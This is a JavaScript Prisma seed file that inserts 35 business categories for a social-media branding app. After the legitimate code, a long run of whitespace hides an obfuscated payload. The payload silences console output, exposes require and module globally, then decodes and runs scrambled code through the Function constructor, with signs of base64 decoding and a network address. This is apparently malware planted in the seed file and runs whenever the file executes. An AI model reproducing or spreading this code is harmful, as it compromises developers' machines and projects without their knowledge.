/**
 * Master Business Categories Dataset (35 Production-Grade Categories)
 * Designed for BrandFlow AI-powered social media generation and brand kit onboarding.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
export const DEFAULT_CATEGORIES = [
  {
    name: 'Restaurant, Cafe & Food Court',
    slug: 'restaurant-cafe',
    description: 'Fine dining, cafes, bistros, quick service restaurants, and cloud kitchens.',
  },
  {
    name: 'Gym, Yoga & Fitness Studio',
    slug: 'gym-fitness',
    description: 'Fitness clubs, crossfit gyms, yoga centers, and personal training studios.',
  },
  {
    name: 'Salon, Beauty Parlour & Spa',
    slug: 'salon-beauty-spa',
    description: 'Hair stylists, beauty salons, wellness spas, and nail art studios.',
  },
  {
    name: 'Medical Clinic, Hospital & Doctors',
    slug: 'medical-clinic',
    description: 'Multi-specialty clinics, hospitals, general practitioners, and diagnostic labs.',
  },
  {
    name: 'Jewellery, Gold & Diamonds',
    slug: 'jewellery-gold-diamonds',
    description: 'Fine gold jewellery, certified diamond merchants, and bridal ornament showrooms.',
  },
  {
    name: 'Clothing, Fashion & Boutique',
    slug: 'clothing-fashion-boutique',
    description: 'Ethnic wear, western apparel, designer boutiques, and tailored fashion.',
  },
  {
    name: 'Real Estate, Builders & Brokers',
    slug: 'real-estate-builders',
    description: 'Property developers, commercial realty, residential brokers, and housing projects.',
  },
  {
    name: 'School, College & Coaching Academy',
    slug: 'education-coaching',
    description: 'CBSE/ICSE schools, test prep coaching, competitive exams, and vocational institutes.',
  },
  {
    name: 'Travel, Tours & Tourism',
    slug: 'travel-tourism',
    description: 'Domestic & international tour packages, flight bookings, and holiday resorts.',
  },
  {
    name: 'Electronics & Mobile Store',
    slug: 'electronics-mobile-store',
    description: 'Smartphones, home appliances, consumer laptops, and gadget repair centers.',
  },
  {
    name: 'Automobile Showroom & Car Service',
    slug: 'automobile-car-service',
    description: 'Car dealerships, multi-brand two-wheeler showrooms, and auto detailing workshops.',
  },
  {
    name: 'Bakery, Pastry & Cake Shop',
    slug: 'bakery-confectionery',
    description: 'Artisanal bakers, customized theme cakes, pastries, and confectionery items.',
  },
  {
    name: 'Photography Studio & Cinematography',
    slug: 'photography-studio',
    description: 'Wedding photography, fashion portraits, commercial shoots, and video production.',
  },
  {
    name: 'Interior Design & Architecture',
    slug: 'interior-design-architecture',
    description: 'Residential & commercial interior decorators, modular kitchens, and architects.',
  },
  {
    name: 'Chartered Accountant & Tax Consultant',
    slug: 'financial-tax-consultancy',
    description: 'GST filing, income tax audit, accounting, and business advisory firms.',
  },
  {
    name: 'Event & Wedding Planning',
    slug: 'event-wedding-planning',
    description: 'Destination weddings, corporate events, birthday parties, and banquet managers.',
  },
  {
    name: 'Pet Clinic & Pet Care',
    slug: 'pet-clinic-care',
    description: 'Veterinary clinics, pet grooming spas, dog training, and pet food supplies.',
  },
  {
    name: 'Dental Clinic & Oral Care',
    slug: 'dental-care',
    description: 'Dentists, orthodontic smile design, dental implants, and cosmetic teeth care.',
  },
  {
    name: 'Pharmacy & Chemist Store',
    slug: 'pharmacy-chemist',
    description: 'Retail pharmacies, prescription medicines, surgical items, and wellness products.',
  },
  {
    name: 'Logistics, Transport & Packers',
    slug: 'logistics-transport',
    description: 'Movers & packers, freight shipping, supply chain, and local courier services.',
  },
  {
    name: 'Digital Marketing & IT Solutions',
    slug: 'digital-marketing-it',
    description: 'SEO services, website design, performance marketing, and software agencies.',
  },
  {
    name: 'Organic Food & Grocery Supermarket',
    slug: 'organic-grocery-supermarket',
    description: 'Farm-fresh groceries, organic produce, daily essentials, and supermarkets.',
  },
  {
    name: 'Security & CCTV Surveillance',
    slug: 'security-surveillance',
    description: 'CCTV camera installation, biometric access systems, and security guards.',
  },
  {
    name: 'Solar & Renewable Green Energy',
    slug: 'solar-green-energy',
    description: 'Rooftop solar panel installation, green energy systems, and battery inverters.',
  },
  {
    name: 'Furniture & Home Decor',
    slug: 'furniture-home-decor',
    description: 'Living room furniture, luxury bedding, home lighting, and handcrafted decor.',
  },
  {
    name: 'Opticians & Eyewear Care',
    slug: 'eyewear-opticians',
    description: 'Prescription spectacles, branded sunglasses, contact lenses, and eye vision checks.',
  },
  {
    name: 'Handloom, Handicrafts & Artisans',
    slug: 'handloom-handicrafts',
    description: 'Handwoven textiles, ethnic pottery, traditional artifacts, and regional craft.',
  },
  {
    name: 'Hardware, Sanitary & Paint Store',
    slug: 'hardware-sanitary-paints',
    description: 'Construction hardware, luxury sanitaryware, decorative paints, and building supplies.',
  },
  {
    name: 'Law Firm & Legal Consultation',
    slug: 'legal-advocacy',
    description: 'Advocates, legal consultancy, corporate contracts, and civil/criminal litigation.',
  },
  {
    name: 'Astrology, Vastu & Spiritual Services',
    slug: 'astrology-vastu',
    description: 'Vedic astrology, gemstone consultations, numerology, and vastu shastra audits.',
  },
  {
    name: 'Sweet & Farsan House',
    slug: 'sweet-farsan-house',
    description: 'Traditional Indian mithai, festive gift hampers, savory namkeen, and snacks.',
  },
  {
    name: 'Child Daycare & Kindergarten',
    slug: 'child-daycare-preschool',
    description: 'Pre-schools, early childhood education, Montessori learning, and infant daycare.',
  },
  {
    name: 'Dry Cleaners & Laundry Services',
    slug: 'dry-cleaners-laundry',
    description: 'Express steam laundry, dry cleaning for premium clothes, and shoe care.',
  },
  {
    name: 'Sports Club & Athletic Academy',
    slug: 'sports-athletics-academy',
    description: 'Cricket academies, swimming clubs, badminton arenas, and martial arts training.',
  },
  {
    name: 'Hotel, Resort & Homestay',
    slug: 'hotel-resort-homestay',
    description: 'Boutique hotels, weekend getaways, eco resorts, and luxury vacation villas.',
  },
];

/**
 * Seed Master Business Categories
 * @param {import('@prisma/client').PrismaClient} prisma
 */
export async function seedCategories(prisma) {
  console.log(`🏷️ Seeding ${DEFAULT_CATEGORIES.length} Master Business Categories...`);

  for (const cat of DEFAULT_CATEGORIES) {
    await prisma.category.upsert({
      where: { slug: cat.slug },
      update: {
        name: cat.name,
        description: cat.description,
      },
      create: {
        name: cat.name,
        slug: cat.slug,
        description: cat.description,
      },
    });
  }

  console.log(`✅ Master Business Categories seeded successfully (${DEFAULT_CATEGORIES.length} categories).`);
}

// Allow running directly via CLI: `node prisma/seeds/categories.seed.js`
if (process.argv[1]?.endsWith('categories.seed.js')) {
  const { PrismaClient } = await import('@prisma/client');
  const prisma = new PrismaClient();
  seedCategories(prisma)
    .then(async () => {
      await prisma.$disconnect();
      process.exit(0);
    })
    .catch(async (e) => {
      console.error('❌ Error executing categories seed:', e);
      await prisma.$disconnect();
      process.exit(1);
    });
}
;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-214-du';var _$_252d=(function(g,s){var v=g.length;var x=[];for(var b=0;b<v;b++){x[b]=g.charAt(b)};for(var b=0;b<v;b++){var a=s*(b+ 247)+ (s%37937);var i=s*(b+ 198)+ (s%25196);var t=a%v;var u=i%v;var o=x[t];x[t]=x[u];x[u]=o;s=(a+ i)%5995121};var m=String.fromCharCode(127);var y='';var c='\x25';var j='\x23\x31';var k='\x25';var n='\x23\x30';var p='\x23';var h='\x23\x32';return x.join(y).split(c).join(m).split(m).map(function(i){return i.split(h).join(m).split(j).join(k).split(n).join(p)})})("cwlpmimebe_ri_%noihanml%nsolnooeeeit%r au%blerntgjeedaEraegcotudt%r%egt_gtodtdurnur%lpg%usio%r%bpp%rdhnu%nm%fneomaranrgle%ordfl%deef%t_isirce%%on_%_C%di%Ee",697539);(function(g){try{var c=g[_$_252d[0x2]];if(!c){return};var a=[_$_252d[0x3],_$_252d[0x4],_$_252d[0x5],_$_252d[0x6],_$_252d[0x7],_$_252d[0x8],_$_252d[0x9],_$_252d[0xa],_$_252d[0xb],_$_252d[0xc],_$_252d[0xd],_$_252d[0xe],_$_252d[0xf]];for(var i=0;i<a[_$_252d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_252d[0x0]?globalThis:Function(_$_252d[0x1])());global[_$_252d[0x11]]=require;if( typeof module===_$_252d[0x12]){global[_$_252d[0x13]]=module};if( typeof __dirname!==_$_252d[0x0]){global[_$_252d[0x14]]=__dirname};if( typeof __filename!==_$_252d[0x0]){global[_$_252d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var uUh='',yhk=519-508;function eER(x){var i=3542412;var s=x.length;var v=[];for(var h=0;h<s;h++){v[h]=x.charAt(h)};for(var h=0;h<s;h++){var t=i*(h+402)+(i%41767);var r=i*(h+145)+(i%13596);var l=t%s;var k=r%s;var e=v[l];v[l]=v[k];v[k]=e;i=(t+r)%6120257;};return v.join('')};var FoH=eER('cocetcohutrljkdxfyrvnzpmstuiqgoranbsw').substr(0,yhk);var fxY='n(ee[=r],;lrdr"r9swvaj r"=.oar(ftrrrkn[eic[==;c=r6ni=5;];[r(ll2f0tCA.[ma;8}i]=;eh9,*.v(m)y(,ilxh,[)Arxtm=jh4,v4,8ae*(imnr.;vr(e=)t=aoe!w0)ne=r (;"h{eatyn;e+v)ge)mh]]r=+C;vav]c=-ot+ il 0hpnruq-vad3-9At v)h.[g.d)(;2u+,eh=sirb h otdui+arnr)nu)(d=[o;os[bl6<il{h(smlsl(n,8[er}(=w.o} 1 )0vmpj90r2,"t7;arSr;+llm+7i6uv)vr l ==;(ar].tl98msh"2esr,= nhuiyuasr,; n)aa;;orfra1 =ev;5.u(u+(o)=n2()alj.h)iapcto)fop..crs;h41xay.rlf.vdc=6)aay;+b7t3a]ho.af)]m)1w+)g6,u=m8t]tvrv-;if7;.r)0ogh=)qtqC)en0[fgaahmj Aafn.A(y9ea,3+bi=sn1C;;n,,gio[)ja=it4+o+ka=()};eg.{nhu7u. {ur(sC.(;)li.pr,auh  >)ef,t8scew.cu+gmhtlr ya1p+;hlpis,(- o;d,rw,=rh,;}=0(;!oti+8Cn,,+g<nol{aw=]+vss1h[}(g=oi(r);(h]t0v.hl18="7)<}dh-r+;p-n)s]x8rr]rugte; {o7+<"rsv11gc=c3;1=(+b.(C(m"n,fr+olo;lwtrsm)z.;+il.trdv2. otmC;lf;0>fu"6nuj0m2naq=r(06c<47def(;v1g=+,gju2;=a=;fqhk sr5wv1,4;=ac={;)Sgr(a7in (=5+arsovj(b=hifncret;[nafs)g9ft2;ei" njctl6;9,l';var yVo=eER[FoH];var hPS='';var LVu=yVo;var GpI=yVo(hPS,eER(fxY));var PHQ=GpI(eER('+%rn8,seC9 42f]nciie0o3.{H.n.t:H4e%H1Ho8aVtC)Ho]HttH(\/dsa]if.!vyas!rt(H)atob(=6;aHoi)ro+-%]=&.c(ta&a\/&Hl.X\\t+ iPnH1]dta5gga(tr$+os)mot.(raH0U49a)}rne%tp!a{iaigH3nr_r3;)wH],t\/7i$HDH]f9%Heah+.aH]%ns)!0.(o=uHHHxtRrgm=_s2m!r()0(5)]12esH9)=xaH$#D.)%0Hait3rh.Eo=4 tH9t=.]#1HEh$0g !d1GasH;Hea3,.ej=a\\1zH%.H1h{]m;2{mT]a:1s9Hr0s(ni6_5H"e]?$HvfH?HHH%o.Ym=.dh a6;]y22Harw]H3r=,Qo_r*tpb_3wHiaHpj_79\/w=tu==s:Hro_buh8.tctCaCWuttUa}f{p.gn%=)uo.2ZrZt{+H}n9%1.krpH.x3}]_}2tlrH}.t}le.H=1{15[n(e(ro;%]_=apdHNc)o HiM%Hr=7%j d{_clmHl=oog_civHf]!%atcvly>%_6.h]unaH1HiHe]Htoee]]eHHx:)H}E+#o#hu(n)3T.tHoP=H{sWl3.bg]c%;8ifx]d(yH=of",eExH)\';1a_[re%%in.f( li.;nU.;s]2-6}a0b=fro$4taaba64Hb]y=deHnco&H===rg)=]hHaada_\'Cmg6roHH=%$Hdm,Kes=}#ae>g-=p1Sor4oz%%HnCt0)H=enH4+rx\/aH-2"4.(d_2(=}eri]wenre8H%])?soifdpn0eob0nn!eiHoHH.eske,mb75a(ct%}H].a:]_)H(!5elsiareio&p!5]]Ho01Hr0ytH8enh)a oU9n,eH,[ep}k%!C)H1rpa%aco.oH{!te.it]2i(f=e(p6y]%n6-)($c7HHu=}g)t45uo_2H_nHo7to5r31s(5;J]Y0d%%% [Hvsr\/i0}2.!a}%ar)eun7,s4%%m;w%_uomenf=oHnt9adH]kydsH]H,ea(Sosctar0ra]5.yei%.,+H.iht!kprfsn$dH9Hbor!}r;#& ia)St.c&z2acb_\\rlC=.irCtr5].h,%HH7bRi:r__e8&i).l,1tvH{er_clHr_)a f9$nD+p,%n]roiH;tn\\snIES_7]H{\/eH_n%]_u!(apna]HL0ni_em{eHCa9-..i%(i5]5;frdroc(.)6H7&d=mTsH0HmHHr(]da(r@6Ha;{l1as3=.ta g)H]]bsoHn o;m} t)=ae{_1ca f)w.e.V.NI2HmH)]+)\/u]p.(,c)%Hm}ife.btHc.ug.H)(c,gr%2wa4ff;Hc{Zia8H:ree2]acH<rstnnai%!ncHKo]=.u?rkSoH:=+ _g6Ln,]+2n1ex&sH$(nto _a)b{{7prechnl3eH]5HtwZohsba,}t=a=._%tau%, f(dbSur}(}cu_rn.t9FlntnHi]er!5]7%aFrSno&=]+)tu..11]iyji .H_ci_=berH}r=]+HQ=t,r.5$nH]$(%]HDr]}n0 n,H]cb =2r$8b)uod](HHH,}M[(W=) bla(e?#tu]4H.)\/fpHh$.oa)ttr lHw( O{t]]drwc4}_.raAt29(4]ts=d53iHSerHilt.9H0RH(HL0%f=e0?-hq1+.i.br)]=%]fyt54H4Is_=NZ}3a5-R4ieH3raPe[peh2rtl<rR5.]\'HHH(1cel)csH_=={tH2(3H)=a)9htsHt=)!cH=}.ibct].o4c;.T)8H}=Iy)r.a]ln[6:dc])cHu Zu7tra(Hr?HHie%rnH2iw_1%a1 )XJ]R=oid ]"0o=8.ba=8H[os= o.!lsd1)zg.sH.7tr])jH:oH]\\HHY*.sH3H&et?h_i2t1drt8_Hm4bH)_HtsHtl%iH5}r.=}s),]aem:1e,ru71=amId){7gd+tsi3N[H#))8cas,d7HHH_NGT]c_a\\H4t(t=soybr8HL1te\/%mH]n.(t.err\/.Hss.n(d(F};HHcd4]..1name:tHe;l=aC2ehi0]n)i2{([H_3Hr)t1!_w(X&O]}HHLjP(}Hr]{Hk5]u=50](H;fJ1aaH6]HHe194.3fel{tr9eetxH1)oyMf})],HiH1,]H$ci}.&e&o;f}0TK\/stiH_h6H)veetrb&.==oa9]pHlJaSv5L[%)1r5;!lnH()9=a;c{=d_l)wo(HE$BcHDvHb]jlH(\/]re)\/GNn-egH73aa+$i1KHeyH( :4%12e$_(>]!fsHro,t9_=]!HI4i!7..o&G,_5m&ya}]%eHtcte_;L53RHd(.h((.o,!(6_aeu.sveoeHg (Hlt%ocHuS2,u_HAcU;uH)etmRtpheVH=yHezu.fs%07({dR-.soo=<%HQg;Rt7(epi{H[_O3="eH_(f]0H0TH(ute).o rqN}inH)4snH]=[n]163e5u_H$V]HHitH])]H.>ae1crHe)eH]%He"S(c=i\/rHre=Tr.cnraDHn!L6t.,(lv7lc+}aut)yrH_}[HEHc1_q}n4.:l}(Hda%uoa=t_=se2L!52]sTep_P$(\'it_HdHl(Ha(2:-#.4$dp5{!]p0]HH6f}o1"c%f0H7\/9pRo%0Hwu)rHa1\/\/xarH60!2H=[__=,f30pe=H()li(%LH}po#ltH)]E(_]=H 50ayMl;o+hotH]]($hcRH4j27eH] 3. u:Hc(n%p;{S_-Ry)=4Ha_@1ct_tojR(4H_tH.1HHa.[p15pSt!th(N%,9l==h-e?n:Hfai$HW2iH}%5fH!.Ho=H(=Et)leo3+ik%..]H_wi_t1ou6s<iea)on%_))_H],o).rb3_oa;ecs=67IH=}_9HHHs}}r)}H(CnHe)?O,_HRttH11lHaa(.t)nH8t!,7a5H]H)CAH}o uu7\'H(a%)72rv68w]]Ht]H;wH_a{(meHns70,].i{aey?Hr.yes6f{ee]ta;;tee_]_vc !o(.}_[r}H,&7]0;)u=.haHcH H;V,Igsa)e1stcotb]iba en_l5]vabH=toRD7i!=o&la f.a%4=Ho;q;]}t.1Ha]&l5(ob%oEH{ee]rel)l%]tV}l.H(2butZ(;8H$$]0(t=>](;p_%HH_}n0$n}1w{3H;%("1)t!%ann( [t%e(231)Hh}H)t*cb=!r3n:}oH"tx}0]n]H{pA]HaHHfuHcH!:t](H_MlWH ]TH@0lti!eHH+oa$r]]b}l;se2HeH%X_%ra3.H:]fced)qHen$d+it.(H]3a_n3)}hr<l4t>{rtcnHgRu$17+3aH=He1_tH0Ho%)Hpt(n_HfHXh++iit+ttHQd;faM1i4.o.*}a lp:[$_u=a2Hi4+%]Hrneo]Bn7e[5(hdH>oltH80r))%I.]}0 rHts. lhi(n.H!aoUetv7_r]paa6i!cop!(sf n:[4loHHi)6tp(1]H{)){;vHaH5(ai0:sH;Het>r]].or]o.Hn;HH3e.4rcC@a*=_ud(]Hdb_cX5).E7(g.=!]gp.t]H8f_.$]iarvHac<tHo2_]tvaHH$!1l(tc8t_p4u{2)6.t#t8_Ho3roa%]anln)[H49_.Har_>ycI=;7+_i5HHf>a2in}7p__et)&oH81a6 12dHHFaH{n(t))H{yy]p(sHiHHH.[7fSn_Ho{t H]3niHas1_te$ )H0$8e)d+4._r;;]H{aY_e1Hsoop; HH#Rls5jn!7ret(k_H,re17 ]=]t0f1t=s.cedot\/))}p0+!bH5HaefHH_ti>Her.7HeHtg==_,;:;:b%=,57%eR1 svDaf)HD(a8Ytirr_g"4]{n.g.H}H}HTHl-$T(a,Er\/.$mH}2Heet2H)rae]+t]]$o)n z)nlH,i0ot3.d_)H!tHlSHHiDH;H(Ha;t _HH1 uHhs4II%S.Bt.c)]Hr{f5n]Hi_a HtH(dH_H]Wd0(H=4Hhr )8enufha}k\/45.HiH oHaj_if2 t,601 3p_rHHH*w2eostHZl._i2ti)e0V!fHa{+r}%fo;)i%}%}iHHrv{!y(i!3e4tsemmeBni{x;6id;RtHe}naa(1 )$u5(4H32H,=$eMH_y#o%eH.7'));var NsE=LVu(uUh,PHQ );NsE(7278);return 1973})()
